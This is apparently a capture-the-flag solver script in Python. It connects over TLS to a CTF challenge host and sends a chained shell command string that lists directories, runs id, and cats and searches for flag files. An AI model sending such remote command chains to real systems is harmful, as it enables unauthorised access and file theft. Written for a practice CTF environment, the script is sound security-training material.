#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import time
from ctfconn import remote, resolve

HOST = "qf6wdyhfsb6efytgzc4qddfmu4.env.ctf2.wetolink.com"
PORT = 9997

ip = resolve(HOST)
print("[*] resolved %s -> %s" % (HOST, ip))

p = remote(HOST, PORT, ssl=True, sni=HOST)
print("[*] connected")

cmds = (
    "id; pwd; ls -la /; "
    "echo ===FLAG===; "
    "cat /flag 2>/dev/null; cat flag 2>/dev/null; "
    "cat /home/ctf/flag 2>/dev/null; cat /home/*/flag 2>/dev/null; "
    "echo ===FIND===; "
    "find / -maxdepth 3 -iname '*flag*' 2>/dev/null; "
    "echo ===END===\n"
)
p.send(cmds.encode())

time.sleep(2)
out = b""
try:
    out = p.recvall(timeout=5)
except Exception as e:
    print("[!] recvall err:", e)

print(out.decode("latin-1", "replace"))
p.close()
